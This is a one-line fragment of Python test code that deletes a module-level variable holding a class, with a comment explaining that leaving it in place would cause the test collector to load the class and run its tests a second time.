del _classe      # a class left in a module variable is loaded, and its tests run, a second time
